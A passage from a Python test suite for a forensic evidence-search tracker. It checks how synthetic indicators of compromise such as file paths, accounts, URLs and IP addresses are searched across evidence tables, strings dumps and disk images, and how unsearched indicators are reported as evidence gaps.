        assert extract("login\\tOperator") == set()
        assert extract("CORP\\tom logged on") == {"account:corp/tom"}
        assert extract("DOMAIN\\nancy") == {"account:domain/nancy"}
        assert extract("Notes@Work.lnk was opened") == {"file:notes@work.lnk"}
        for addr in ("jdoe@example.com", "jdoe@files.zip", "jdoe@docs.md"):
            assert extract(f"mail from {addr} arrived") == {f"email:{addr}"}

    def test_a_term_no_search_could_contain_is_no_pivot(self):
        assert ip._search_terms("path:c:/documents and settings/jdoe/ntuser.dat")
        assert ip._search_terms("path:c:\\temp\\x.exe")
        assert not ip._is_pivotable("file:tab\there.txt")
        assert not ip._is_pivotable("account:corp/\\tAdmin")

    def test_classes_are_whole_name_parts(self):
        assert ip.source_classes("analysis/1/software_registry_ProfileList.csv") == {"generic"}
        assert ip.source_classes("analysis/1/FileList.csv") == {"filesystem"}
        assert ip.source_classes("analysis/plaso_supertimeline.csv") == {"timeline"}
        assert ip.source_classes("analysis/EvtxECmd_Output.csv") == {"eventlog"}

    def test_an_unclassified_table_is_owed_only_when_it_holds_the_indicator(self, tmp_path):
        case = _case(tmp_path, sources=["analysis/1/FileList.csv", "evidence/notes.txt"])
        tables = tmp_path / "analysis" / "1"
        (tables / "hive_KeyA.csv").write_text("path,value\nRun,C:\\Temp\\TOOL.EXE\n", encoding="utf-8")
        (tables / "hive_KeyB.csv").write_bytes("name\ntool.exe started\n".encode("utf-16-le"))
        (tables / "hive_KeyC.csv").write_text("name\nnotepad.exe\n", encoding="utf-8")
        sources = ip.evidence_sources(case)
        targets = ip.relevant_targets("file:tool.exe", sources, root=case)
        assert targets[0] == "analysis/1/FileList.csv"
        assert "evidence/notes.txt" in targets
        assert "analysis/1/hive_KeyA.csv" in targets and "analysis/1/hive_KeyB.csv" in targets
        assert "analysis/1/hive_KeyC.csv" not in targets
        held, absent = ip.generic_fit("file:tool.exe", sources, case)
        assert sorted(held) == ["analysis/1/hive_KeyA.csv", "analysis/1/hive_KeyB.csv"] and absent == 1
        # Without the case root no table is read and none is owed.
        assert not any(t.startswith("analysis/1/hive_") for t in ip.relevant_targets("file:tool.exe", sources))

    def test_a_url_owes_the_tables_that_hold_its_host_not_its_file_name(self, tmp_path):
        """A URL is searched for in full and by its host (the leave sweep's
        term, core.ioc_catalog.url_host), never by its last segment: a table
        that holds a same-named file owes it no search."""
        from core.evidence_leave import entity_term
        url = "url:http://dl.example.net/kit/1.txt"
        assert ip._search_terms(url) == ["http://dl.example.net/kit/1.txt", "dl.example.net"]
        assert ip._search_terms("url:http://203.0.113.9:8080/gate/") == ["http://203.0.113.9:8080/gate/", "203.0.113.9"]
        assert ip._search_terms("url:http://intranet/1.txt") == ["http://intranet/1.txt"]
        # A host the ledger refuses as an address is no term of a URL either.
        for host in ("127.0.0.1", "0.0.0.0", "169.254.1.1", "239.255.255.250"):
            local = f"http://{host}:8080/a.ps1"
            assert not ip._is_pivotable("ip:" + host)
            assert ip._search_terms("url:" + local) == [local] and entity_term(local, "url")[1] == (local,)
        # One rule at both sites: the sweep's listing token is the pivot's short term.
        assert entity_term(ip.ioc_value(url), "url")[1][-1] == ip._search_terms(url)[-1]
        case = _case(tmp_path)
        tables = tmp_path / "analysis" / "1"
        tables.mkdir(parents=True)
        (tables / "hive_KeyA.csv").write_text("name\nC:\\pkg\\package_data\\1.txt\n", encoding="utf-8")
        (tables / "hive_KeyB.csv").write_text("host,uri\ndl.example.net,/kit/1.txt\n", encoding="utf-8")
        (tables / "hive_KeyC.csv").write_text("line\nGET http://dl.example.net/kit/1.txt\n", encoding="utf-8")
        sources = ip.evidence_sources(case)
        held, absent = ip.generic_fit(url, sources, case)
        assert sorted(held) == ["analysis/1/hive_KeyB.csv", "analysis/1/hive_KeyC.csv"] and absent == 1

        def text(pattern):      # the call text as observe_search reads it
            blob = "table_table_grep " + json.dumps({"path": "x.csv", "pattern": pattern})
            return ip._as_written(blob.lower().replace("\\\\", "\\"))
        assert not ip._indicator_searched(url, text("1\\.txt"))
        assert ip._indicator_searched(url, text("dl\\.example\\.net"))
        # The host finds the row; the row shows the URL only with its path tail.
        assert ip._row_shows(url, {"host": "dl.example.net", "uri": "/kit/1.txt"})
        assert not ip._row_shows(url, {"host": "dl.example.net", "uri": "/other/2.txt"})
        assert not ip._row_shows(url, {"name": "C:\\pkg\\package_data\\1.txt"})

    def test_an_unchanged_table_is_read_once_per_term(self, tmp_path, monkeypatch):
        case = _case(tmp_path)
        table = tmp_path / "analysis" / "1" / "hive_Key.csv"
        table.parent.mkdir(parents=True)
        table.write_text("name\nevil.exe\n", encoding="utf-8")
        ip._TABLE_TERMS.clear()
        opened = []
        real_open = open

        def _counting_open(path, *a, **kw):
            if str(path) == str(table):
                opened.append(path)
            return real_open(path, *a, **kw)

        monkeypatch.setattr("builtins.open", _counting_open)
        assert ip._table_holds(table, ["evil.exe"]) == {"evil.exe"}
        assert ip._table_holds(table, ["evil.exe"]) == {"evil.exe"}
        assert len(opened) == 1
        table.write_text("name\nother.exe, and a longer row\n", encoding="utf-8")
        assert ip._table_holds(table, ["evil.exe"]) == set()
        assert len(opened) == 2

    def test_a_refresh_keeps_a_source_already_searched(self, tmp_path):
        case = _case(tmp_path, sources=[f"analysis/1/hive_Key{i}.csv" for i in range(5)],
                     claims=["The tool dropper.exe was run from the Temp folder."])
        for i in range(3):
            (tmp_path / "analysis" / "1" / f"hive_Key{i}.csv").write_text(
                f"row{i},dropper.exe\n", encoding="utf-8")
        ledger = ip.refresh_pivots(case)
        pivot = ledger["pivots"]["file:dropper.exe"]
        owed = [t for t in pivot["targets"] if t.startswith("analysis/1/hive_")]
        assert sorted(owed) == [f"analysis/1/hive_Key{i}.csv" for i in range(3)]
        assert pivot["generic_checked_absent"] == 2
        pivot["targets"][owed[0]] = "searched"
        ip.save_pivots(case, ledger)
        # The searched table no longer holds the name: it stays searched.
        (tmp_path / owed[0]).write_text("rewritten\n", encoding="utf-8")
        again = ip.refresh_pivots(case)["pivots"]["file:dropper.exe"]
        assert again["targets"][owed[0]] == "searched"

    def test_every_segment_of_a_split_image_is_a_container(self):
        for seg in ("evidence/img.E01", "evidence/img.E02", "evidence/img.Ex03", "evidence/img.s02"):
            assert "disk" in ip.source_classes(seg), seg
        assert ip.source_classes("evidence/app.log.001") == {"generic"}

    def test_a_bare_dot_com_name_is_no_file(self):
        from core.entities import extract
        assert extract("The user visited example.com daily.") == set()
        assert "file:x.com" in extract("It ran C:\\Windows\\x.com at logon.")


class TestTheReportSaysWhatWasNotSearched:
    """Evidence Gaps names the indicators not searched for in every relevant
    source, the most owed first, capped; a host's report counts its own
    sources only."""

    def _pending(self, monkeypatch, pivots):
        monkeypatch.setattr(ip, "open_pivots", lambda case_dir: pivots)

    def test_nothing_open_means_no_line(self, monkeypatch, tmp_path):
        self._pending(monkeypatch, [])
        assert ip.gap_lines(tmp_path) == []

    def test_the_line_names_the_indicators_and_their_sources(self, monkeypatch, tmp_path):
        pivots = [{"ioc": f"ip:203.0.113.{i}", "origin": "",
                   "pending": [f"analysis/CORP-WS0{j}_security.csv" for j in range(1, 3 if i else 4)]}
                  for i in range(8)]
        self._pending(monkeypatch, pivots)
        line, = ip.gap_lines(tmp_path)
        assert line.startswith("- Not searched for in every relevant source (8 indicator(s)): "
                               "`203.0.113.0` (3 sources), `203.0.113.1` (2 sources)")
        assert line.endswith(" and 2 more")
        de, = ip.gap_lines(tmp_path, "de")
        assert de.startswith("- Nicht in jeder relevanten Quelle gesucht (8 Indikator(en)): "
                             "`203.0.113.0` (3 Quellen)") and de.endswith(" und 2 weitere")

    def test_an_indicator_the_analyst_named_is_marked(self, monkeypatch, tmp_path):
        self._pending(monkeypatch, [{"ioc": "user:jane.doe", "origin": ip._ANALYST_ORIGIN,
                                     "pending": ["analysis/CORP-WS01_security.csv"]}])
        assert "`jane.doe` (1 source, named in the brief)" in ip.gap_lines(tmp_path)[0]
        assert "(1 Quelle, in der Fallbeschreibung genannt)" in ip.gap_lines(tmp_path, "de")[0]

    def test_a_hosts_report_counts_its_own_sources(self, monkeypatch, tmp_path):
        self._pending(monkeypatch, [
            {"ioc": "user:jane.doe", "origin": "", "pending": ["analysis/CORP-WS01_security.csv"]},
            {"ioc": "ip:203.0.113.9", "origin": "", "pending": ["analysis/CORP-WS02_security.csv"]}])
        line, = ip.gap_lines(tmp_path, host="CORP-WS02")
        assert "`203.0.113.9` (1 source)" in line and "jane.doe" not in line


# ── a path, a key or an account searched by its last component ───────────────
#
# Synthetic rows only. ``_seen`` hands the records over as the toolbox does
# (agent.toolbox.take_shown_records): the shown ones and every returned one.

TL = "evidence/timeline.csv"
TEMP = "path:c:/windows/temp/svchost.exe"
ACCT = "account:corp/jdoe"


def _owed(tmp_path, iocs, targets=(TL,)):
    (tmp_path / ".atlas").mkdir(parents=True, exist_ok=True)
    ip.save_pivots(tmp_path, {"pivots": {i: {"origin": "C0001", "targets": {t: "pending" for t in targets}}
                                         for i in iocs}})
    return tmp_path


def _seen(case, tool, args, data, shown_ids=None, *, cid=None):
    from core import shown_rows as S
    result = json.dumps({**({"_atlas_call_id": cid} if cid else {}), **data}, indent=2, ensure_ascii=False)
    shown = (S.shown_records(data, shown_ids) or [], S.shown_records(data, None))
    return ip.observe_search(case, blob=f"{tool} " + json.dumps(args, ensure_ascii=False), result=result,
                             shown=shown)


def _grep(case, pattern, hits, *, capped=False, source=TL, shown_ids=None, **extra):
    data = {"success": True, "path": source, "pattern": pattern, "hits": hits, "hit_cap_reached": capped, **extra}
    return _seen(case, "table_table_grep", {"path": source, "pattern": pattern}, data, shown_ids)


def _strings(case, pattern, matches, source="evidence/disk/mft.raw", **args):
    data = {"success": True, "file": source, "pattern": pattern, "matches": matches}
    return _seen(case, "strings_strings_grep", {"file_path": source, "pattern": pattern, **args}, data)


def _query(case, where, rows, source=TL, **extra):
    data = {"success": True, "path": source, "rows": rows, "returned_rows": len(rows), "matched_rows": len(rows),
            "hit_cap_reached": False, **extra}
    return _seen(case, "table_table_query", {"path": source, "where": where}, data)


def _pending(case):
    return {(p["ioc"], t) for p in ip.open_pivots(case) for t in p["pending"]}


SPLIT_ROWS = [{"_row": i, "FileName": "svchost.exe", "ParentPath": f".\\Windows\\{d}"}
              for i, d in enumerate(("System32", "SysWOW64", "WinSxS"))]
JOINED_ROWS = [{"_row": i, "Path": f"C:\\Windows\\{d}\\svchost.exe"} for i, d in enumerate(("System32", "SysWOW64"))]


class TestTheRowsThatShowAShortenedIndicator:
    @pytest.mark.parametrize("ioc,row,shows", [
        (TEMP, {"Path": "C:\\Windows\\System32\\svchost.exe"}, False),
        (TEMP, {"Path": "C:\\Users\\x\\mytemp\\svchost.exe"}, False),
        (TEMP, {"Path": "C:\\Windows\\Temp\\svchost.exe.mui"}, False),
        (TEMP, {"Path": "\\Device\\HarddiskVolume3\\Windows\\Temp\\svchost.exe"}, True),
        (TEMP, {"FileName": "svchost.exe", "ParentPath": ".\\Windows\\Temp"}, True),
        (TEMP, {"FileName": "svchost.exe", "ParentPath": ".\\Windows\\System32"}, False),
        ("path:c:/users/jane.doe/kit/tool.exe", {"Path": "C:\\Windows\\System32\\tool.exe", "Tag": "kit"}, False),
        (TEMP, "System32\\svchost.exe | temp", False),
        (TEMP, "@1234 svchost.exe", False),
        ("reg:hklm/software/microsoft/windows/currentversion/run/updater",
         {"KeyPath": "HKLM\\Software\\Microsoft\\Windows\\CurrentVersion\\Run", "ValueName": "Updater"}, True),
        ("reg:hklm/software/microsoft/windows/currentversion/run/updater", "Run: Updater", True),
        (ACCT, {"EventData": {"TargetDomainName": "CORP", "TargetUserName": "jdoe"}}, True),
        (ACCT, {"EventData": {"TargetDomainName": "OTHER", "TargetUserName": "jdoe"}}, False),
        (ACCT, {"Subject": "CORP\\jdoe"}, True),
        (ACCT, {"Upn": "jdoe@corp"}, True),
        ("path:c:/$recycle.bin/s-1-5-21/$r1.exe", {"Path": "C:\\$Recycle.Bin\\S-1-5-21\\$R1.exe"}, True),
        ("url:http://update.example.com/a/b.bin", {"host": "update.example.com", "uri": "/a/b.bin"}, True),
        ("ip:203.0.113.44", {"Description": "logon from 203.0.113.44"}, True),
    ])
    def test_a_row_shows_the_folder_and_the_name(self, ioc, row, shows):
        assert ip._row_shows(ioc, row) is shows

    def test_the_estate_count_credits_the_full_value_only(self):
        assert ip._row_shows(TEMP, {"Path": "C:\\Windows\\Temp\\svchost.exe"}, exact=True)
        assert not ip._row_shows(TEMP, {"FileName": "svchost.exe", "ParentPath": ".\\Windows\\Temp"}, exact=True)


class TestAbsenceNeedsAProbeThatFindsEveryRecord:
    """A no-row settles a pair only for a search that would have found every
    spelling of the indicator; a folder and a name joined settle only where
    the source writes them joined."""

    @pytest.mark.parametrize("probe,settles", [
        (r"svchost\.exe", True), ("svchost.exe", True), (r"temp[\\/]+svchost\.exe", True),
        (r"\btemp[\\/]+svchost\.exe\b", True), (r"c:/windows/temp[\\/]+svchost\.exe", False),
        (r"c:[\\/]+windows[\\/]+temp[\\/]+svchost\.exe", False), (r"temp/svchost\.exe", False),
        (r"^temp[\\/]+svchost\.exe$", False), (r"(?<![\\/])temp[\\/]+svchost\.exe", False),
        (r"(?-i:temp)[\\/]+svchost\.exe", False), (r"svchost\.exe$", False), ("svchost(", False),
    ])
    def test_a_path_no_row_on_a_joined_table(self, tmp_path, probe, settles):
        case = _owed(tmp_path, [TEMP, "path:c:/windows/system32/cmd.exe"])
        _grep(case, r"cmd\.exe", [{"_row": 0, "Path": "C:\\Windows\\System32\\cmd.exe"}])   # the table writes paths whole
        closed = _grep(case, probe + "|zz9", [], capped=True, terms_with_no_row=[probe, "zz9"])
        assert (closed == [f"{TEMP} -> {TL}"]) is settles, closed

    @pytest.mark.parametrize("probe,settles", [
        ("corp/jdoe", False), (r"corp\\jdoe", False), (r"^corp[\\/]+jdoe$", False),
        (r"corp[\\/]+jdoe", True), ("jdoe", True)])
    def test_an_account_no_row_on_a_joined_table(self, tmp_path, probe, settles):
        case = _owed(tmp_path, [ACCT, "account:corp/asmith"])
        _grep(case, "asmith", [{"_row": 0, "Account": "CORP\\asmith"}])
        closed = _grep(case, probe + "|zz9", [], capped=True, terms_with_no_row=[probe, "zz9"])
        assert (closed == [f"{ACCT} -> {TL}"]) is settles, closed

    @pytest.mark.parametrize("probe,settles", [(r"^203\.0\.113\.44$", False), (r"\b203\.0\.113\.44\b", True),
                                               ("203.0.113.44", True)])
    def test_an_address_no_row(self, tmp_path, probe, settles):
        case = _owed(tmp_path, ["ip:203.0.113.44"])
        closed = _grep(case, probe + "|zz9", [], capped=True, terms_with_no_row=[probe, "zz9"])
        assert bool(closed) is settles

    def test_a_complete_full_path_search_with_one_separator_stays_owed(self, tmp_path):
        case = _owed(tmp_path, [TEMP])
        assert _grep(case, r"c:/windows/temp/svchost\.exe", []) == []
        assert _grep(case, r"svchost\.exe", []) == [f"{TEMP} -> {TL}"]

    def test_a_narrowed_search_no_call_scoped_settles(self, tmp_path):
        case = _owed(tmp_path, [TEMP])
        none = {"terms_with_no_row": [r"svchost\.exe", "zz9"]}
        data = {"success": True, "path": TL, "hits": [], "hit_cap_reached": True, **none}
        for args in ({"time_start": "2031-01-01"}, {"time_end": "2031-01-02"}, {"sheet": "Sheet1"},
                     {"ignore_case": False}):
            assert _seen(case, "table_table_grep", {"path": TL, "pattern": r"svchost\.exe|zz9", **args}, data) == []
        assert _strings(case, r"svchost\.exe", [], source=TL, min_length=8) == []
        assert _strings(case, r"svchost\.exe", [], source=TL, case_insensitive=False) == []
        assert _strings(case, r"svchost\.exe", [], source=TL) == [f"{TEMP} -> {TL}"]

    @staticmethod
    def _counted(case, per):
        pattern = r"203\.0\.113\.44|svchost\.exe"
        counts = [{"path": f"/c/{src}", "matched_rows": n,
                   "terms": [{"term": r"203\.0\.113\.44", "rows": n}, {"term": r"svchost\.exe", "rows": n}]}
                  for src, n in per]
        data = {"success": True, "pattern": pattern, "counted": f"counted in {len(per)} tables", "counts": counts,
                "note": "counts only, complete; no rows are returned for a count across tables"}
        return _seen(case, "table_table_grep", {"path": per[0][0], "pattern": pattern,
                                                "sources": [src for src, _n in per[1:]]}, data)

    @pytest.mark.parametrize("a,b", [("evidence/alpha.csv", "evidence/bravo.csv"),
                                     ("evidence/h1/Security.csv", "evidence/h2/Security.csv")])
    def test_a_count_across_tables_settles_only_the_tables_it_counted_none_on(self, tmp_path, a, b):
        case = _owed(tmp_path, ["ip:203.0.113.44", TEMP], targets=(a, b))
        closed = self._counted(case, ((a, 400), (b, 0)))
        assert sorted(closed) == [f"ip:203.0.113.44 -> {b}", f"{TEMP} -> {b}"]
        assert _pending(case) == {("ip:203.0.113.44", a), (TEMP, a)}

    def test_a_source_counted_through_its_parsed_tables_needs_every_count_at_zero(self, tmp_path):
        evtx, h1, h2 = "evidence/h1/Security.evtx", "analysis/h1/Security.csv", "analysis/h2/Security.csv"
        case = _owed(tmp_path, ["ip:203.0.113.44"], targets=(evtx,))
        assert self._counted(case, ((h1, 0), (h2, 400))) == []
        assert self._counted(case, ((h1, 0),)) == [f"ip:203.0.113.44 -> {evtx}"]


class TestTheLayoutOfASource:
    def test_a_name_search_over_a_raw_structure_leaves_the_path_owed(self, tmp_path):
        mft = "evidence/disk/mft.raw"
        case = _owed(tmp_path, [TEMP], targets=(mft,))
        assert _strings(case, r"svchost\.exe", ["@1234 svchost.exe", "@9000 svchost.exe"]) == []
        assert _strings(case, r"temp[\\/]+svchost\.exe", []) == []
        assert ip._layout_rec(ip.load_pivots(case)["layout"], mft, TEMP).get("split")
        assert _strings(case, ["zz9", r"svchost\.exe"], [], ) == [f"{TEMP} -> {mft}"]   # its name nowhere

    def test_a_raw_source_that_also_holds_whole_paths_keeps_the_narrowed_no_row_owed(self, tmp_path):
        mft = "evidence/disk/mft.raw"
        case = _owed(tmp_path, [TEMP], targets=(mft,))
        _strings(case, r"svchost\.exe", ["@1234 svchost.exe", "@5678 C:\\Windows\\System32\\svchost.exe"])
        assert _strings(case, r"temp[\\/]+svchost\.exe", []) == []
        rec = ip._layout_rec(ip.load_pivots(case)["layout"], mft, TEMP)
        assert rec.get("joined") and rec.get("split")

    def test_a_raw_lines_layout_counts_only_for_the_name_it_holds(self, tmp_path):
        raw, kit = "evidence/mem.raw", "path:c:/programdata/kit/evil.dll"
        case = _owed(tmp_path, [TEMP, kit], targets=(raw,))
        assert _strings(case, r"evil\.dll", ["@100 C:\\ProgramData\\kit\\evil.dll"], source=raw) == [
            f"{kit} -> {raw}"]
        assert _strings(case, r"temp[\\/]+svchost\.exe", [], source=raw) == []   # another name's whole path
        data = {"success": True, "file": raw, "pattern": r"svchost\.exe", "hit_cap_reached": True,
                "matches": ["@200 C:\\Windows\\System32\\svchost.exe"]}
        assert _seen(case, "strings_strings_grep", {"file_path": raw, "pattern": r"svchost\.exe"}, data) == [
            f"{TEMP} -> {raw}"]                                                     # its own name seen whole

    def test_a_split_table_searched_narrowed_first_stays_owed(self, tmp_path):
        case = _owed(tmp_path, [TEMP])
        assert _grep(case, r"temp[\\/]+svchost\.exe", []) == []
        assert TEMP in ip.load_pivots(case)["held"]
        assert _grep(case, r"svchost\.exe", SPLIT_ROWS, capped=True) == []
        assert _pending(case) == {(TEMP, TL)} and not ip.load_pivots(case)["held"]

    def test_a_narrowed_no_row_settles_once_the_table_shows_it_writes_paths_whole(self, tmp_path):
        case = _owed(tmp_path, [TEMP])
        assert _grep(case, r"temp[\\/]+svchost\.exe", []) == []
        assert _grep(case, r"svchost\.exe", JOINED_ROWS, capped=True) == [f"{TEMP} -> {TL}"]
        assert not ip.load_pivots(case)["held"]

    def test_a_joined_table_settles_after_another_indicators_name_search(self, tmp_path):
        case = _owed(tmp_path, [TEMP, "path:c:/windows/system32/cmd.exe"])
        assert _grep(case, r"cmd\.exe", [{"_row": 0, "Path": "C:\\Windows\\System32\\cmd.exe"}]) == [
            f"path:c:/windows/system32/cmd.exe -> {TL}"]
        assert _grep(case, r"temp[\\/]+svchost\.exe", []) == [f"{TEMP} -> {TL}"]

    def test_a_full_path_and_name_table_is_joined(self, tmp_path):
        case = _owed(tmp_path, [TEMP])
        rows = [{"_row": i, "FullPath": f"C:\\Windows\\{d}\\svchost.exe", "FileName": "svchost.exe"}
                for i, d in enumerate(("System32", "SysWOW64"))]
        assert _grep(case, r"svchost\.exe", rows, capped=True) == []
        assert _grep(case, r"temp[\\/]+svchost\.exe", []) == [f"{TEMP} -> {TL}"]

    def test_a_complete_name_search_settles_a_table_and_raw_lines_only_where_each_names_its_folder(
            self, tmp_path):
        mft, files, usn = "evidence/disk/mft.raw", "evidence/files.csv", "analysis/usnjrnl.csv"
        case = _owed(tmp_path, [TEMP], targets=(TL, files, usn, mft))
        assert _grep(case, r"svchost\.exe", JOINED_ROWS) == [f"{TEMP} -> {TL}"]
        # A table row returned and shown is read whole: split columns, or a
        # name whose folder the table writes nowhere (a journal's parent number).
        assert _grep(case, r"svchost\.exe", SPLIT_ROWS, source=files) == [f"{TEMP} -> {files}"]
        usn_rows = [{"_row": i, "Name": "svchost.exe", "Extension": ".exe", "EntryNumber": 1000 + i,
                     "ParentEntryNumber": 77, "UpdateReasons": "FileCreate|Close"} for i in range(4)]
        assert _grep(case, r"svchost\.exe", usn_rows, source=usn, capped=True) == []
        assert _grep(case, r"svchost\.exe", usn_rows, source=usn, shown_ids=[0, 1, 2]) == []
        assert _grep(case, r"svchost\.exe", usn_rows, source=usn) == [f"{TEMP} -> {usn}"]
        # A raw line with the name alone is a fragment: owed, complete or not.
        assert _strings(case, r"svchost\.exe", ["@1234 svchost.exe", "@5678 C:\\Windows\\System32\\svchost.exe"]
                        ) == []
        assert _pending(case) == {(TEMP, mft)}

    def test_a_name_no_row_settles_on_every_layout(self, tmp_path):
        mft = "evidence/disk/mft.raw"
        case = _owed(tmp_path, [TEMP], targets=(TL, mft))
        _grep(case, r"svchost\.exe", SPLIT_ROWS, capped=True)
        _strings(case, r"svchost\.exe", ["@1234 svchost.exe"])
        assert _grep(case, r"svchost\.exe|zz9", [], capped=True, terms_with_no_row=[r"svchost\.exe"]) == [
            f"{TEMP} -> {TL}"]
        assert _strings(case, [r"svchost\.exe"], [], source=mft) == [f"{TEMP} -> {mft}"]

    def test_a_paths_split_row_does_not_decide_an_accounts_layout(self, tmp_path):
        case = _owed(tmp_path, [TEMP, ACCT])
        _grep(case, r"svchost\.exe", SPLIT_ROWS, capped=True)
        _grep(case, "jdoe", [{"_row": 0, "Account": "OTHER\\jdoe"}], capped=True)
        assert _grep(case, r"corp[\\/]+jdoe", []) == [f"{ACCT} -> {TL}"]


class TestTheSearchThatSettlesIsNamed:
    """Once a source has shown how it writes a path, a key or an account,
    a search that left it owed and every later nudge name the search that
    settles it there: the narrowed pattern where rows write it whole, the
    two-column query where a column holds the name alone, the parsed table
    where only strings lines hold the name alone."""
    MFT = "evidence/disk/mft.raw"
    ACT = "search the table it is parsed into (parse it first where none exists) with pattern"
    QUERY = 'search table.table_query where=["filename~svchost.exe", "<folder column>~temp"]'

    def _noted(self, case, tool, args, data):
        from core import shown_rows as S
        notes: list = []
        closed = ip.observe_search(case, blob=f"{tool} " + json.dumps(args), result=json.dumps(data),
                                   shown=(S.shown_records(data, None) or [], S.shown_records(data, None)),
                                   notes=notes)
        return closed, notes

    def _strings(self, case, matches, source=None, pattern=r"svchost\.exe"):
        source = source or self.MFT
        return self._noted(case, "strings_strings_grep", {"file_path": source, "pattern": pattern},
                           {"success": True, "file": source, "pattern": pattern, "matches": matches})

    def _table(self, case, pattern, hits, source=TL, capped=True):
        return self._noted(case, "table_table_grep", {"path": source, "pattern": pattern},
                           {"success": True, "path": source, "pattern": pattern, "hits": hits,
                            "hit_cap_reached": capped})

    def test_a_name_alone_in_strings_gets_a_note_naming_the_parsed_table(self, tmp_path):
        case = _owed(tmp_path, [TEMP], targets=(self.MFT,))
        closed, notes = self._strings(case, ["@1234 svchost.exe", "@9000 svchost.exe"])
        assert closed == [] and len(notes) == 1
        assert notes[0].startswith(f"[ioc pivot] path c:/windows/temp/svchost.exe is still owed on {self.MFT}: "
                                   "its strings hold svchost.exe without its folder")
        assert self.ACT + " svchost.exe." in notes[0]

    def test_a_column_holding_the_name_alone_gets_the_two_column_query(self, tmp_path):
        case = _owed(tmp_path, [TEMP])
        closed, notes = self._table(case, r"svchost\.exe", SPLIT_ROWS)
        assert closed == [] and notes == [
            f"[ioc pivot] path c:/windows/temp/svchost.exe is still owed on {TL}: its rows hold svchost.exe "
            f"in the column filename, apart from its folder: {self.QUERY}."]
        closed, notes = self._table(case, r"temp[\\/]+svchost\.exe", [])    # the joined probe on it
        assert closed == [] and notes and self.QUERY in notes[0]

    def test_rows_writing_the_path_whole_get_the_narrowed_pattern(self, tmp_path):
        case = _owed(tmp_path, [TEMP])
        closed, notes = self._table(case, r"svchost\.exe", JOINED_ROWS)
        assert closed == [] and notes == [
            f"[ioc pivot] path c:/windows/temp/svchost.exe is still owed on {TL}: its rows write the path "
            "whole: search pattern temp[\\\\/]+svchost.exe."]

    def test_no_note_once_settled_or_before_the_layout_is_known(self, tmp_path):
        case = _owed(tmp_path, [TEMP], targets=(self.MFT, TL))
        closed, notes = self._strings(case, ["@5678 C:\\Windows\\Temp\\svchost.exe"])
        assert closed == [f"{TEMP} -> {self.MFT}"] and notes == []
        closed, notes = self._table(case, r"temp[\\/]+svchost\.exe", [], capped=False)   # held: no row, layout unknown
        assert closed == [] and notes == [] and TEMP in ip.load_pivots(case)["held"]

    def test_an_account_alone_in_strings_names_its_domain(self, tmp_path):
        raw = "evidence/disk/sec.raw"
        case = _owed(tmp_path, [ACCT], targets=(raw,))
        _closed, notes = self._strings(case, ["@40 jdoe"], source=raw, pattern="jdoe")
        assert len(notes) == 1 and "its strings hold jdoe without its domain" in notes[0]

    def test_the_nudge_asks_each_source_for_the_search_that_settles_it(self, tmp_path):
        ip_ioc = "ip:10.0.0.7"
        files = "evidence/files.csv"
        case = _owed(tmp_path, [TEMP, ip_ioc], targets=(TL, files, self.MFT))
        self._strings(case, ["@1234 svchost.exe"])
        self._table(case, r"svchost\.exe", JOINED_ROWS)
        self._table(case, r"svchost\.exe", SPLIT_ROWS, source=files)
        before = ip.format_pivot_nudge(ip.open_pivots(case)).splitlines()
        assert {f"- {t} (2 owed): pattern 10.0.0.7|svchost.exe" for t in (TL, files, self.MFT)} <= set(before)
        lines = ip.format_pivot_nudge(ip.open_pivots(case), case_dir=case).splitlines()
        assert f"- {TL} (2 owed): pattern 10.0.0.7|temp[\\\\/]+svchost.exe" in lines
        assert (f"- {files} (2 owed): pattern 10.0.0.7; its rows hold svchost.exe in the column filename, "
                f"apart from its folder: {self.QUERY}") in lines
        raw = next(ln for ln in lines if ln.startswith(f"- {self.MFT} "))
        assert raw.startswith(f"- {self.MFT} (2 owed): pattern 10.0.0.7; its strings hold svchost.exe "
                              "without its folder, so no strings search can rule out c:/windows/temp/svchost.exe")
        assert raw.endswith(self.ACT + " svchost.exe")

    def test_a_source_owing_only_a_split_path_prints_no_pattern(self, tmp_path):
        case = _owed(tmp_path, [TEMP], targets=(self.MFT,))
        self._strings(case, ["@1234 svchost.exe"])
        raw = [ln for ln in ip.format_pivot_nudge(ip.open_pivots(case), case_dir=case).splitlines()
               if ln.startswith(f"- {self.MFT} ")]
        assert raw == [f"- {self.MFT} (1 owed): " + ip._settling_act(ip.load_pivots(case)["layout"], self.MFT,
                                                                       TEMP)[1]]
        assert not raw[0].split("owed): ", 1)[1].startswith("pattern")

    def test_paths_alone_in_strings_get_one_act_per_source(self, tmp_path, monkeypatch):
        evil, run = "path:c:/users/public/evil.exe", "path:c:/programdata/x1/run.dll"
        case = _owed(tmp_path, [TEMP, evil, run], targets=(self.MFT,))
        closed, notes = self._strings(case, ["@10 svchost.exe", "@20 evil.exe", "@30 run.dll"],
                                      pattern=r"svchost\.exe|evil\.exe|run\.dll")
        assert closed == [] and notes == [
            f"[ioc pivot] path c:/windows/temp/svchost.exe, path c:/users/public/evil.exe, path "
            f"c:/programdata/x1/run.dll are still owed on {self.MFT}: its strings hold svchost.exe, evil.exe, "
            "run.dll without their folder, so no strings search can rule out c:/windows/temp/svchost.exe, "
            "c:/users/public/evil.exe, c:/programdata/x1/run.dll there: " + self.ACT
            + " svchost.exe|evil.exe|run.dll."]
        line = next(ln for ln in ip.format_pivot_nudge(ip.open_pivots(case), case_dir=case).splitlines()
                    if ln.startswith(f"- {self.MFT} "))
        assert line.count(self.ACT) == 1 and line.count("its strings hold") == 1
        assert sorted(line.rsplit(self.ACT + " ", 1)[1].split("|")) == ["evil.exe", "run.dll", "svchost.exe"]
        # The budget counts the act: a second source no longer fits beside it.
        case2 = _owed(tmp_path / "b", [TEMP, evil, run], targets=(self.MFT,))
        self._strings(case2, ["@10 svchost.exe", "@20 evil.exe", "@30 run.dll"],
                      pattern=r"svchost\.exe|evil\.exe|run\.dll")
        pivots = ip.open_pivots(case2) + [{"ioc": "ip:10.0.0.7", "origin": "C0001", "pending": [TL]}]
        monkeypatch.setattr(ip, "_NUDGE_PATTERN_BUDGET", 200)
        assert "(1 more source, 1 more indicator search: in a later reminder)" in ip.format_pivot_nudge(
            pivots, case_dir=case2)
        assert f"- {TL} (1 owed)" in ip.format_pivot_nudge(pivots)

    def test_a_layout_seen_in_a_parsed_table_names_that_table(self, tmp_path):
        evtx, csv_ = "evidence/h/Security.evtx", "analysis/h/Security.csv"
        case = _owed(tmp_path, [ACCT], targets=(evtx,))
        rows = [{"_row": i, "TargetDomainName": "OTHER", "TargetUserName": "jdoe"} for i in range(3)]
        closed, notes = self._table(case, "jdoe", rows, source=csv_)
        assert closed == [] and notes == [
